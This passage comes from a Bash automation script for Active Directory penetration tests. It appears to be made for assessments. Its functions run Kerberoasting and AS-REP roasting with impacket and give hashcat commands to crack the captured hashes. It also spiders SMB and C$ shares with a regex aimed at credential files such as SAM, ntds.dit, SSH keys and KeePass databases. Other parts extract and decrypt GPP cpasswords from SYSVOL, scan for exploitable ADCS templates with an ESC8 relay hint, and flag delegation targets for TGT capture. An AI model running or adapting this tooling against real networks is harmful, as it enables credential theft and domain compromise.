        zip_file=$(find "$bdir" -name "*.zip" 2>/dev/null | head -1)
        [[ -n "$zip_file" ]] && break
    done

    local json_count; json_count=$(find "$bdir" -name "*.json" 2>/dev/null | wc -l)

    if [[ -n "$zip_file" ]]; then
        found "BloodHound data collected: ${zip_file}"
        result "9" "BloodHound" "OK" "Data: ${zip_file}"
    elif [[ "$json_count" -gt 0 ]]; then
        found "BloodHound data collected: ${json_count} JSON file(s) in ${bdir}/"
        result "9" "BloodHound" "OK" "Data: ${json_count} JSON files"
    else
        invest "BloodHound collection failed — check ${bdir}/collection_*.log"
        result "9" "BloodHound" "INVESTIGATE" "Check collection.log"
    fi
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP D — CREDENTIAL ATTACKS
# ════════════════════════════════════════════════════════════════════════════

check_kerberoasting() {
    section "10. Kerberoasting"
    ldap_gate || { result "10" "Kerberoasting" "SKIP" "auth failed"; return; }
    check_tool impacket-GetUserSPNs || { result "10" "Kerberoasting" "SKIP" "tool missing"; return; }

    local cdir="${OUTDIR}/04-credentials"
    local hfile="${cdir}/kerberoast_hashes.txt"

    info "Requesting TGS hashes for all SPN accounts..."
    if [[ $KRB_TGT -eq 1 ]]; then
        local _dch=(); [[ -n "$DC_FQDN" && "$DC_FQDN" != "$DC_IP" ]] && _dch=(-dc-host "$DC_FQDN")
        cmd "impacket-GetUserSPNs ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP}${_dch:+ -dc-host ${DC_FQDN}} -k -no-pass -request -outputfile $hfile"
        KRB5CCNAME="$KRB5CCNAME" impacket-GetUserSPNs "${DOMAIN}/${AD_USER}" \
            -dc-ip "${DC_IP}" "${_dch[@]}" -k -no-pass -request -outputfile "$hfile" \
            2>/dev/null | tee "${cdir}/kerberoast_run.txt"
    elif [[ -n "$AD_PASS" ]]; then
        cmd "impacket-GetUserSPNs ${DOMAIN}/${AD_USER}:'${AD_PASS}' -dc-ip ${DC_IP} -request -outputfile $hfile"
        impacket-GetUserSPNs "${DOMAIN}/${AD_USER}:${AD_PASS}" -dc-ip "${DC_IP}" \
            -request -outputfile "$hfile" 2>/dev/null | tee "${cdir}/kerberoast_run.txt"
    else
        cmd "impacket-GetUserSPNs ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP} -hashes :${NTLM_HASH} -request -outputfile $hfile"
        impacket-GetUserSPNs "${DOMAIN}/${AD_USER}" -dc-ip "${DC_IP}" \
            -hashes ":${NTLM_HASH}" -request -outputfile "$hfile" 2>/dev/null | \
            tee "${cdir}/kerberoast_run.txt"
    fi

    if [[ -s "$hfile" ]]; then
        local cnt; cnt=$(grep -c '^\$krb5tgs' "$hfile" 2>/dev/null); cnt=${cnt:-0}
        found "${cnt} kerberoastable hash(es) captured: ${hfile}"
        invest "Crack: hashcat -m 13100 ${hfile} /usr/share/wordlists/rockyou.txt"
        result "10" "Kerberoasting" "VULNERABLE" "${cnt} TGS hashes — hashcat -m 13100"
    else
        ok "No Kerberoastable accounts"
        result "10" "Kerberoasting" "NOT_VULN" "No SPN accounts"
    fi
}

check_asrep() {
    section "11. AS-REP Roasting"
    ldap_gate || { result "11" "AS-REP Roasting" "SKIP" "auth failed"; return; }
    check_tool impacket-GetNPUsers || { result "11" "AS-REP Roasting" "SKIP" "tool missing"; return; }

    local cdir="${OUTDIR}/04-credentials"
    local hfile="${cdir}/asrep_hashes.txt"

    info "Requesting AS-REP hashes..."
    if [[ $KRB_TGT -eq 1 ]]; then
        local _dch=(); [[ -n "$DC_FQDN" && "$DC_FQDN" != "$DC_IP" ]] && _dch=(-dc-host "$DC_FQDN")
        cmd "impacket-GetNPUsers ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP}${_dch:+ -dc-host ${DC_FQDN}} -k -no-pass -request -format hashcat -outputfile $hfile"
        KRB5CCNAME="$KRB5CCNAME" impacket-GetNPUsers "${DOMAIN}/${AD_USER}" \
            -dc-ip "${DC_IP}" "${_dch[@]}" -k -no-pass -request -format hashcat -outputfile "$hfile" \
            2>/dev/null | tee "${cdir}/asrep_run.txt"
    elif [[ -n "$AD_PASS" ]]; then
        cmd "impacket-GetNPUsers ${DOMAIN}/${AD_USER}:'${AD_PASS}' -dc-ip ${DC_IP} -request -format hashcat -outputfile $hfile"
        impacket-GetNPUsers "${DOMAIN}/${AD_USER}:${AD_PASS}" -dc-ip "${DC_IP}" \
            -request -format hashcat -outputfile "$hfile" 2>/dev/null | tee "${cdir}/asrep_run.txt"
    else
        cmd "impacket-GetNPUsers ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP} -hashes :${NTLM_HASH} -request -format hashcat -outputfile $hfile"
        impacket-GetNPUsers "${DOMAIN}/${AD_USER}" -dc-ip "${DC_IP}" \
            -hashes ":${NTLM_HASH}" -request -format hashcat -outputfile "$hfile" 2>/dev/null | \
            tee "${cdir}/asrep_run.txt"
    fi

    if [[ -s "$hfile" ]]; then
        local cnt; cnt=$(grep -c '^\$krb5asrep' "$hfile" 2>/dev/null); cnt=${cnt:-0}
        found "${cnt} AS-REP hash(es) captured: ${hfile}"
        invest "Crack: hashcat -m 18200 ${hfile} /usr/share/wordlists/rockyou.txt"
        result "11" "AS-REP Roasting" "VULNERABLE" "${cnt} AS-REP hashes — hashcat -m 18200"
    else
        ok "No AS-REP roastable accounts"
        result "11" "AS-REP Roasting" "NOT_VULN" "No pre-auth disabled accounts"
    fi
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP E — SMB SHARES
# ════════════════════════════════════════════════════════════════════════════

check_shares() {
    section "12. Share Enumeration"
    ldap_gate || { result "12" "Share Enumeration" "SKIP" "auth failed"; return; }

    local sdir="${OUTDIR}/05-shares"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    info "Shares on DC (${DC_IP})..."
    cmd "$NXC smb ${DC_IP} -u $AD_USER $(_auth_show) --shares"
    KRB5CCNAME="$KRB5CCNAME" $NXC smb "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        --shares 2>/dev/null | tee "${sdir}/dc_shares.txt"

    if [[ $USE_KERBEROS -eq 1 ]]; then
        local _smbmap_host="${DC_FQDN:-${DC_IP}}"
        cmd "smbmap -H ${_smbmap_host} -u $AD_USER --no-pass -k -d ${DOMAIN}"
        KRB5CCNAME="$KRB5CCNAME" smbmap -H "${_smbmap_host}" -u "$AD_USER" \
            --no-pass -k -d "${DOMAIN}" 2>/dev/null | tee "${sdir}/smbmap_dc.txt"
    elif [[ -n "$NTLM_HASH" ]]; then
        cmd "smbmap -H ${DC_IP} -u $AD_USER -p aad3b435b51404eeaad3b435b51404ee:${NTLM_HASH} -d ${DOMAIN}"
        smbmap -H "${DC_IP}" -u "$AD_USER" \
            -p "aad3b435b51404eeaad3b435b51404ee:${NTLM_HASH}" \
            -d "${DOMAIN}" 2>/dev/null | tee "${sdir}/smbmap_dc.txt"
    else
        cmd "smbmap -H ${DC_IP} -u $AD_USER -p '${AD_PASS}' -d ${DOMAIN}"
        smbmap -H "${DC_IP}" -u "$AD_USER" -p "${AD_PASS}" \
            -d "${DOMAIN}" 2>/dev/null | tee "${sdir}/smbmap_dc.txt"
    fi

    if [[ -n "$SUBNET" ]]; then
        info "Shares across subnet ${SUBNET}..."
        cmd "$NXC smb ${SUBNET} -u $AD_USER $(_auth_show) --shares"
        KRB5CCNAME="$KRB5CCNAME" $NXC smb "${SUBNET}" -u "$AD_USER" "${pass_flag[@]}" \
            --shares 2>/dev/null | tee "${sdir}/subnet_shares.txt"
    fi

    # Flag non-standard shares
    local std="ADMIN\$|IPC\$|C\$|SYSVOL|NETLOGON|PRINT\$"
    local custom
    custom=$(grep -oP "(?<=\s{2})\S+(?=\s+(READ|WRITE))" "${sdir}/dc_shares.txt" 2>/dev/null | \
        grep -vEi "$std" || true)

    if [[ -n "$custom" ]]; then
        found "Non-standard share(s) on DC:"
        echo "$custom" | while IFS= read -r s; do invest "  $s"; done
        result "12" "Share Enumeration" "VULNERABLE" "Non-standard shares: $(echo "$custom" | tr '\n' ' ')"
    else
        ok "Only standard shares on DC"
        result "12" "Share Enumeration" "OK" "No non-standard shares"
    fi
}

check_sysvol() {
    section "13. NETLOGON / SYSVOL / GPP"
    ldap_gate || { result "13" "SYSVOL GPP" "SKIP" "auth failed"; return; }
    if [[ -z "$AD_PASS" && $USE_KERBEROS -eq 0 ]]; then
        invest "smbclient requires password or Kerberos ticket — skipping SYSVOL download"
        return
    fi

    local sdir="${OUTDIR}/05-shares"
    local smb_target="${DC_IP}"
    local -a smb_auth
    if [[ $USE_KERBEROS -eq 1 ]]; then
        smb_auth=(-k -U "${AD_USER}")
        smb_target="${DC_FQDN:-${DC_IP}}"
    else
        smb_auth=(-U "${DOMAIN}/${AD_USER}%${AD_PASS}")
    fi

    info "Listing NETLOGON..."
    cmd "smbclient //${smb_target}/NETLOGON $(_auth_show) -c ls"
    KRB5CCNAME="$KRB5CCNAME" smbclient "//${smb_target}/NETLOGON" "${smb_auth[@]}" \
        -c 'ls' 2>/dev/null | tee "${sdir}/netlogon_list.txt"

    info "Downloading NETLOGON scripts..."
    cmd "smbclient //${smb_target}/NETLOGON $(_auth_show) -c 'prompt OFF; recurse ON; mget *'"
    ( cd "${sdir}/netlogon_scripts" && \
      KRB5CCNAME="$KRB5CCNAME" smbclient "//${smb_target}/NETLOGON" "${smb_auth[@]}" \
          -c 'prompt OFF; recurse ON; mget *' 2>/dev/null ) || true

    local script_creds
    script_creds=$(grep -riE "password|passwd|net use.*/user|runas|ConvertTo-SecureString|-AsPlainText" \
        "${sdir}/netlogon_scripts/" 2>/dev/null | head -20 || true)
    if [[ -n "$script_creds" ]]; then
        found "Credential content in NETLOGON scripts:"
        echo "$script_creds" | while IFS= read -r l; do invest "  $l"; done
        result "13" "SYSVOL GPP" "VULNERABLE" "Credentials in NETLOGON scripts"
    fi

    info "Listing SYSVOL..."
    cmd "smbclient //${smb_target}/SYSVOL $(_auth_show) -c 'recurse ON; ls'"
    KRB5CCNAME="$KRB5CCNAME" smbclient "//${smb_target}/SYSVOL" "${smb_auth[@]}" \
        -c 'recurse ON; ls' 2>/dev/null | tee "${sdir}/sysvol_list.txt"

    # nxc GPP modules — read SYSVOL and auto-decrypt GPP passwords / autologon creds
    # (read-only; complements the manual cpassword grep below).
    local pf=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pf=(-H "$NTLM_HASH"); [[ $USE_KERBEROS -eq 1 ]] && pf=(-k)
    local gmod
    for gmod in gpp_password gpp_autologin; do
        cmd "$NXC smb ${DC_IP} -u $AD_USER $(_auth_show) -M ${gmod}"
        KRB5CCNAME="$KRB5CCNAME" $NXC smb "${DC_IP}" -u "$AD_USER" "${pf[@]}" -M "$gmod" \
            2>/dev/null | tee "${sdir}/${gmod}.txt"
    done
    local gpp_creds
    gpp_creds=$(grep -hiE "Found|Password|Username" "${sdir}/gpp_password.txt" "${sdir}/gpp_autologin.txt" 2>/dev/null \
        | grep -ivE "no .*(found|password)|not found|error" || true)
    [[ -n "$gpp_creds" ]] && { found "GPP creds via nxc:"; echo "$gpp_creds" | while IFS= read -r l; do invest "  $l"; done; }

    # Hunt GPP cpassword (manual)
    local cpass_hits
    cpass_hits=$(grep -ri 'cpassword="[^"]' "${sdir}/" 2>/dev/null || true)

    if [[ -z "$cpass_hits" ]]; then
        # Download and search
        local sdl="${sdir}/sysvol_download"; mkdir -p "$sdl"
        cmd "smbclient //${smb_target}/SYSVOL $(_auth_show) -c 'prompt OFF; recurse ON; mget *'"
        ( cd "$sdl" && \
          KRB5CCNAME="$KRB5CCNAME" smbclient "//${smb_target}/SYSVOL" "${smb_auth[@]}" \
              -c 'prompt OFF; recurse ON; mget *' 2>/dev/null ) || true
        cpass_hits=$(grep -ri 'cpassword="[^"]' "${sdl}/" 2>/dev/null || true)
    fi

    if [[ -n "$cpass_hits" || -n "$gpp_creds" ]]; then
        if [[ -n "$cpass_hits" ]]; then
            # Capture the first cpassword for the summary decrypt hint (set outside the
            # while-subshell so it survives).
            GPP_CPASS=$(echo "$cpass_hits" | grep -oP 'cpassword="\K[^"]+' | head -1)
            found "GPP cpassword found in SYSVOL:"
            echo "$cpass_hits" | while IFS= read -r l; do
                invest "  $l"
                local h; h=$(echo "$l" | grep -oP 'cpassword="\K[^"]+')
                [[ -n "$h" ]] && invest "  Decrypt: gpp-decrypt '${h}'"
            done
        fi
        result "13" "SYSVOL GPP" "VULNERABLE" "GPP credentials found (cpassword/nxc GPP module)"
    else
        ok "No GPP cpassword found"
        result "13" "SYSVOL GPP" "OK" "No GPP cpassword"
    fi
}

# Build the de-duplicated spider/content-hunt target list (DC + target + any hosts
# seen during share/network enumeration). Echoes one IP per line.
_spider_targets() {
    local sdir="${OUTDIR}/05-shares" ndir="${OUTDIR}/01-network"
    local -a t=("$DC_IP")
    [[ -n "$TARGET_IP" && "$TARGET_IP" != "$DC_IP" ]] && t+=("$TARGET_IP")
    local src ip
    for src in "${sdir}/subnet_shares.txt" "${ndir}/nxc_smb_hosts.txt"; do
        [[ -f "$src" ]] || continue
        while IFS= read -r ip; do
            [[ -n "$ip" ]] && t+=("$ip")
        done < <(grep -oP '\b\d+\.\d+\.\d+\.\d+\b' "$src" 2>/dev/null | sort -u)
    done
    printf '%s\n' "${t[@]}" | sort -u
}

check_spider() {
    section "14. Spider Share Index"
    ldap_gate || { result "14" "Spider Index" "SKIP" "auth failed"; return; }

    local sdir="${OUTDIR}/05-shares"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)
    local spider_base; spider_base="$(realpath "${sdir}/spider")"

    local -a unique_targets
    mapfile -t unique_targets < <(_spider_targets)

    # ── Non-C$ shares: full metadata index via spider_plus (fast; provides mtime for the
    #    newest-first listing). C$/ADMIN$ are EXCLUDED here — walking the whole Windows
    #    drive is huge and, on signing-required DCs, triggers reconnect thrashing.
    #    --smb-timeout 15 further reduces drop/reconnect churn.
    local excl='print$,ipc$,c$,admin$'
    info "Indexing non-C\$ shares (metadata) across ${#unique_targets[@]} host(s)..."
    : > "${sdir}/spider_run.txt"
    local host host_dir
    for host in "${unique_targets[@]}"; do
        host_dir="${spider_base}/${host}"; mkdir -p "$host_dir"
        info "  spider_plus (non-C\$) → ${host}"
        cmd "$NXC smb $host -u $AD_USER $(_auth_show) --smb-timeout 15 -M spider_plus -o OUTPUT_FOLDER=${host_dir} EXCLUDE_FILTER=${excl}"
        KRB5CCNAME="$KRB5CCNAME" $NXC smb "$host" -u "$AD_USER" "${pass_flag[@]}" --smb-timeout 15 \
            -M spider_plus -o "OUTPUT_FOLDER=${host_dir}" "EXCLUDE_FILTER=${excl}" \
            2>/dev/null | tee -a "${sdir}/spider_run.txt"
    done

    # ── C$: targeted, depth-bounded built-in spider of the loot folders ONLY (Users,
    #    Windows.old, $Recycle.Bin). Never descends the live C:\Windows tree, so it stays
    #    fast and doesn't thrash. --regex flags creds/hives; --only-files keeps output lean.
    local c_regex='(?i)(\bSAM\b|\bSYSTEM\b|\bSECURITY\b|ntds\.dit|unattend|sysprep|autologon|\.kdbx|\.kdb|id_rsa|\.ppk|\.pem|\.pfx|\.p12|\.key|web\.config|\.config|\.rdp|\.vnc|\.ovpn|passw|pwd|cred|secret|\.txt|\.xml|\.ini|\.ps1|\.bat|\.vbs)'
    local cfile="${sdir}/spider_cdollar.txt"; : > "$cfile"
    local folder
    for host in "${unique_targets[@]}"; do
        for folder in Users Windows.old '$Recycle.Bin'; do
            info "  C\$ spider → ${host}: \\${folder} (depth-bounded, loot regex)"
            cmd "$NXC smb $host -u $AD_USER $(_auth_show) --smb-timeout 15 --spider C\$ --spider-folder '${folder}' --depth 5 --only-files --regex '<loot-regex>'"
            KRB5CCNAME="$KRB5CCNAME" $NXC smb "$host" -u "$AD_USER" "${pass_flag[@]}" --smb-timeout 15 \
                --spider 'C$' --spider-folder "$folder" --depth 5 --only-files --regex "$c_regex" \
                2>/dev/null | tee -a "$cfile"
        done
    done

    # Post-process the non-C$ per-host JSON: (1) every file newest-first, (2) interesting
    # filenames. python3 keeps this robust across netexec JSON-format variations.
    local recent_file="${sdir}/spider_recent_files.txt"
    local interesting_file="${sdir}/spider_interesting.txt"
    local total=0 inter_n=0

    if command -v python3 &>/dev/null; then
        local pyout
        pyout=$(python3 -I - "$spider_base" "$recent_file" "$interesting_file" <<'PYEOF'
import sys, os, json, re, datetime
base, recent_out, interesting_out = sys.argv[1], sys.argv[2], sys.argv[3]
pat = re.compile(r'(?i)('
    r'\.kdbx|\.kdb|\.pfx|\.p12|\.ppk|\.pem|\.key|id_rsa|\.rdp|\.vnc|\.ovpn|'
    r'web\.config|unattend|sysprep|autologon|\.ps1|\.bat|\.cmd|\.vbs|\.ini|'
    r'\.xml|\.config|\.txt|\.log|\.csv|passw|pwd|cred|secret|'
    r'\bSAM\b|\bSYSTEM\b|\bSECURITY\b|ntds\.dit|\.aws|\.ssh|\.gpg|\.ovpn'
    r')')

def parse_mtime(meta):
    for k, v in meta.items():
        if 'mtime' in k.lower() or 'modif' in k.lower():
            try:
                return float(v), str(v)
            except (ValueError, TypeError):
                pass
            s = str(v)
            for fmt in ('%Y-%m-%d %H:%M:%S', '%Y-%m-%dT%H:%M:%S',
                        '%Y-%m-%d %H:%M:%S.%f', '%a %b %d %H:%M:%S %Y'):
                try:
                    return datetime.datetime.strptime(s[:19] if 'T' in s else s[:19], fmt).timestamp(), s
                except ValueError:
                    continue
            try:
                return datetime.datetime.fromisoformat(s).timestamp(), s
            except ValueError:
                return 0.0, s
    return 0.0, ''

def get_size(meta):
    for k, v in meta.items():
        if 'size' in k.lower():
            return str(v)
    return ''

records = []
for root, _, files in os.walk(base):
    for f in files:
        if not f.endswith('.json'):
            continue
        host = os.path.basename(root) or os.path.splitext(f)[0]
        try:
            with open(os.path.join(root, f), encoding='utf-8', errors='replace') as fh:
                data = json.load(fh)
        except Exception:
            continue
        if not isinstance(data, dict):
            continue
        for share, files_d in data.items():
            if not isinstance(files_d, dict):
                continue
            for path, meta in files_d.items():
                if not isinstance(meta, dict):
                    meta = {}
                mt, mraw = parse_mtime(meta)
                sz = get_size(meta)
                full = ('\\\\%s\\%s' % (share, path)).replace('/', '\\')
                records.append((mt, mraw, sz, host, full))

records.sort(key=lambda r: r[0], reverse=True)
with open(recent_out, 'w') as rf:
    rf.write('%-25s %12s  %-15s %s\n' % ('MODIFIED', 'SIZE', 'HOST', 'PATH'))
    for mt, mraw, sz, host, full in records:
        rf.write('%-25s %12s  %-15s %s\n' % (mraw or '?', sz or '?', host, full))

inter = [r for r in records if pat.search(r[4])]
with open(interesting_out, 'w') as inf:
    for mt, mraw, sz, host, full in inter:
        inf.write('%-25s %12s  %-15s %s\n' % (mraw or '?', sz or '?', host, full))

print('TOTAL_FILES=%d' % len(records))
print('INTERESTING_FILES=%d' % len(inter))
PYEOF
)
        total=$(sed -n 's/^TOTAL_FILES=//p' <<<"$pyout"); total=${total:-0}
        inter_n=$(sed -n 's/^INTERESTING_FILES=//p' <<<"$pyout"); inter_n=${inter_n:-0}
    else
        cmderr "python3 not found — falling back to filename grep over raw JSON"
        grep -rhoiE '"[^"]*(\.kdbx|\.pfx|\.ppk|id_rsa|web\.config|passw|cred|secret|\.pem|\.key|\.txt)[^"]*"' \
            "${spider_base}/" 2>/dev/null | sort -u > "$interesting_file" || true
        inter_n=$(wc -l < "$interesting_file" 2>/dev/null); inter_n=${inter_n:-0}
    fi

    # Merge C$ built-in spider hits (already regex-filtered) into the interesting list.
    local c_hits=0 c_matches
    if [[ -s "$cfile" ]]; then
        c_matches=$(grep -ioE 'C\$[\\/][^[:space:]]*' "$cfile" 2>/dev/null | sort -u || true)
        if [[ -n "$c_matches" ]]; then
            c_hits=$(echo "$c_matches" | grep -c .)
            { echo "# --- C\$ loot candidates (Users / Windows.old / \$Recycle.Bin) ---"; echo "$c_matches"; } >> "$interesting_file"
        fi
    fi

    local total_interesting=$(( inter_n + c_hits ))
    if [[ "$total_interesting" -gt 0 ]]; then
        found "Interesting files (${inter_n} on non-C\$ shares, ${c_hits} under C\$) — ${interesting_file}:"
        head -50 "$interesting_file" 2>/dev/null | while IFS= read -r l; do invest "  $l"; done
        [[ "$total_interesting" -gt 50 ]] && invest "  ... (${total_interesting} total — see ${interesting_file})"
        result "14" "Spider Index" "VULNERABLE" "${total_interesting} interesting file(s) — see spider_interesting.txt"
    else
        ok "No obviously interesting files (non-C\$ index + C\$ loot dirs)"
        result "14" "Spider Index" "OK" "Spider complete — ${#unique_targets[@]} host(s), ${total} non-C\$ file(s) indexed; C\$ loot dirs scanned"
    fi

    # Full non-C$ index, newest-first, printed so the freshest files are easy to eyeball.
    if [[ -s "$recent_file" ]]; then
        info "All non-C\$ indexed files, newest first (full list: ${recent_file}):"
        cat "$recent_file"
    fi
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP F — ADCS
# ════════════════════════════════════════════════════════════════════════════

check_adcs() {
    section "15. ADCS — Vulnerable Templates"
    ldap_gate || { result "15" "ADCS" "SKIP" "auth failed"; return; }
    check_tool certipy-ad || { result "15" "ADCS" "SKIP" "certipy-ad not found"; return; }

    local adir="${OUTDIR}/06-adcs"

    info "Scanning for vulnerable certificate templates..."
    # Auth: certipy works fine with a password, so prefer it (USE_KERBEROS gate) like the
    # other system tools; only use -k on the genuine Kerberos-only fallback.
    local -a ca_auth; local ca_show
    if [[ $USE_KERBEROS -eq 1 ]]; then
        ca_auth=(-k -no-pass); ca_show="-k -no-pass"
        if [[ -n "$DC_FQDN" && "$DC_FQDN" != "$DC_IP" ]]; then
            ca_auth+=(-target "$DC_FQDN"); ca_show="${ca_show} -target ${DC_FQDN}"
        fi
    elif [[ -n "$AD_PASS" ]]; then
        ca_auth=(-p "$AD_PASS"); ca_show="-p '${AD_PASS}'"
    else
        ca_auth=(-hashes ":${NTLM_HASH}"); ca_show="-hashes :${NTLM_HASH}"
    fi

    # certipy defaults to LDAPS (636). Many DCs have a broken/absent LDAPS cert, which
    # resets the connection ("ssl wrapping error") and yields no output. Try ldaps first,
    # then fall back to plain ldap (389). -stdout guarantees results are captured even if
    # certipy writes no file. First scheme that doesn't error wins.
    local scheme ok_scheme=""
    for scheme in ldaps ldap; do
        local sf="${adir}/certipy_${scheme}.txt"
        info "certipy find (ldap-scheme=${scheme})..."
        cmd "certipy-ad find -u ${AD_USER}@${DOMAIN} ${ca_show} -dc-ip ${DC_IP} -ldap-scheme ${scheme} -stdout -vulnerable -output ${adir}/vuln"
        KRB5CCNAME="$KRB5CCNAME" certipy-ad find -u "${AD_USER}@${DOMAIN}" "${ca_auth[@]}" \
            -dc-ip "${DC_IP}" -ldap-scheme "${scheme}" -stdout -vulnerable -output "${adir}/vuln" \
            2>&1 | tee "$sf"
        if grep -qiE "ssl wrapping error|connection reset|got error|traceback|errno [0-9]|name or service not known|invalid server" "$sf" 2>/dev/null; then
            invest "  certipy errored over ${scheme} — trying next scheme..."
            continue
        fi
        ok_scheme="$scheme"; cp "$sf" "${adir}/certipy_run.txt" 2>/dev/null; break
    done

    # Parse whichever output exists: certipy's file (prefix varies by version) or the
    # captured stdout.
    local vuln_src="" cand
    for cand in "${adir}/vuln.txt" "${adir}/vuln_Certipy.txt" "${adir}/certipy_run.txt"; do
        [[ -f "$cand" ]] && { vuln_src="$cand"; break; }
    done

    if [[ -n "$vuln_src" ]] && grep -qiE "Certificate Authorities|Certificate Templates|Template Name" "$vuln_src" 2>/dev/null; then
        local esc_hits
        esc_hits=$(grep -iE "ESC[0-9]+|\[!\] Vulnerab" "$vuln_src" 2>/dev/null || true)
        if [[ -n "$esc_hits" ]]; then
            # Capture CA + first (vulnerable, since -vulnerable) template for the summary hint.
            ADCS_CA=$(grep -iE "CA Name" "$vuln_src" 2>/dev/null | head -1 | sed -E 's/.*:[[:space:]]*//' | tr -d '\r')
            ADCS_TEMPLATE=$(grep -iE "Template Name" "$vuln_src" 2>/dev/null | head -1 | sed -E 's/.*:[[:space:]]*//' | tr -d '\r')
            found "ADCS vulnerabilities detected (over ${ok_scheme:-ldap}):"
            grep -iE "ESC[0-9]+|Vulnerab" "$vuln_src" 2>/dev/null | head -40 | \
                while IFS= read -r l; do invest "  $l"; done
            result "15" "ADCS" "VULNERABLE" "ESC vulnerabilities found — see ${vuln_src}"
        else
            ok "No vulnerable ADCS templates found (certipy ran over ${ok_scheme:-ldap})"
            result "15" "ADCS" "NOT_VULN" "No ESC vulnerabilities"
        fi
    else
        invest "certipy returned no ADCS data over either LDAP scheme — check ${adir}/certipy_ldaps.txt / certipy_ldap.txt"
        result "15" "ADCS" "INVESTIGATE" "certipy produced no usable output"
    fi

    # Supplementary CA enumeration via nxc (read-only; complements certipy).
    local pf=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pf=(-H "$NTLM_HASH"); [[ $USE_KERBEROS -eq 1 ]] && pf=(-k)
    cmd "$NXC ldap ${DC_IP} -u $AD_USER $(_auth_show) -M adcs"
    KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pf[@]}" -M adcs \
        2>/dev/null | tee "${adir}/nxc_adcs.txt"
    local ca_names
    ca_names=$(grep -iE "Found PKI|CA Name|Enrollment" "${adir}/nxc_adcs.txt" 2>/dev/null | head -5 || true)
    [[ -n "$ca_names" ]] && { invest "Certificate Authorities (nxc):"; echo "$ca_names" | while IFS= read -r l; do invest "  $l"; done; }

    # Web enrollment check (ESC8)
    info "Checking ADCS web enrollment endpoint..."
    local http_code
    cmd "curl -s -o /dev/null -w '%{http_code}' http://${DC_IP}/certsrv/"
    http_code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 \
        "http://${DC_IP}/certsrv/" 2>/dev/null)
    if [[ "$http_code" == "200" || "$http_code" == "401" ]]; then
        invest "ADCS web enrollment active on DC (HTTP ${http_code}) — ESC8 candidate"
        invest "  certipy relay -ca ${DC_IP} -template DomainController"
    else
        ok "No ADCS web enrollment on DC (${http_code:-no response})"
    fi
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP G — DELEGATION
# ════════════════════════════════════════════════════════════════════════════

check_delegation() {
    section "16-17. Delegation Enumeration"
    ldap_gate || { result "16" "Unconstrained Delegation" "SKIP" "auth failed"; return; }
    check_tool impacket-findDelegation || { result "16" "Unconstrained Delegation" "SKIP" "tool missing"; return; }

    local ddir="${OUTDIR}/07-delegation"

    info "Enumerating all delegation..."
    if [[ $KRB_TGT -eq 1 ]]; then
        local _dch=(); [[ -n "$DC_FQDN" && "$DC_FQDN" != "$DC_IP" ]] && _dch=(-dc-host "$DC_FQDN")
        cmd "impacket-findDelegation ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP}${_dch:+ -dc-host ${DC_FQDN}} -k -no-pass"
        KRB5CCNAME="$KRB5CCNAME" impacket-findDelegation "${DOMAIN}/${AD_USER}" \
            -dc-ip "${DC_IP}" "${_dch[@]}" -k -no-pass 2>/dev/null | tee "${ddir}/delegation_all.txt"
    elif [[ -n "$AD_PASS" ]]; then
        cmd "impacket-findDelegation ${DOMAIN}/${AD_USER}:'${AD_PASS}' -dc-ip ${DC_IP}"
        impacket-findDelegation "${DOMAIN}/${AD_USER}:${AD_PASS}" -dc-ip "${DC_IP}" \
            2>/dev/null | tee "${ddir}/delegation_all.txt"
    else
        cmd "impacket-findDelegation ${DOMAIN}/${AD_USER} -dc-ip ${DC_IP} -hashes :${NTLM_HASH}"
        impacket-findDelegation "${DOMAIN}/${AD_USER}" -dc-ip "${DC_IP}" \
            -hashes ":${NTLM_HASH}" 2>/dev/null | tee "${ddir}/delegation_all.txt"
    fi

    # Also check with nxc
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)
    cmd "$NXC ldap ${DC_IP} -u $AD_USER $(_auth_show) --trusted-for-delegation"
    KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        --trusted-for-delegation 2>/dev/null | tee "${ddir}/trusted_for_deleg.txt"

    # Unconstrained (exclude DC)
    local dc_short; dc_short=$(echo "${DC_FQDN%%.*}" | tr '[:lower:]' '[:upper:]')
    local unconstrained
    unconstrained=$(grep -iE "Unconstrained" "${ddir}/delegation_all.txt" 2>/dev/null | \
        grep -iv "$dc_short\|$DC_IP" || true)

    if [[ -n "$unconstrained" ]]; then
        found "Non-DC machine(s) with UNCONSTRAINED delegation:"
        echo "$unconstrained" | while IFS= read -r l; do
            found "  $l"
            invest "  Coerce DC auth to this host + capture TGT with Rubeus monitor"
        done
        result "16" "Unconstrained Delegation" "VULNERABLE" "$(echo "$unconstrained" | head -1)"
    else
        ok "No non-DC unconstrained delegation found"
        result "16" "Unconstrained Delegation" "NOT_VULN" "None found"
    fi

    # Constrained — match "Constrained" / "Resource-Based Constrained" but NOT "Unconstrained"
    # (the \b word boundary before 'constrained' fails inside "Unconstrained", which is
    # preceded by 'n'). This was previously mis-flagging unconstrained rows as constrained.
    local constrained
    constrained=$(grep -iE "\bconstrained" "${ddir}/delegation_all.txt" 2>/dev/null || true)

    if [[ -n "$constrained" ]]; then
        # Account = first column; SPN = the service/host token in DelegationRightsTo.
        CONSTRAINED_ACCT=$(echo "$constrained" | head -1 | awk '{print $1}')
        CONSTRAINED_SPN=$(echo "$constrained" | head -1 | grep -oE '[A-Za-z0-9]+/[^[:space:]]+' | head -1)
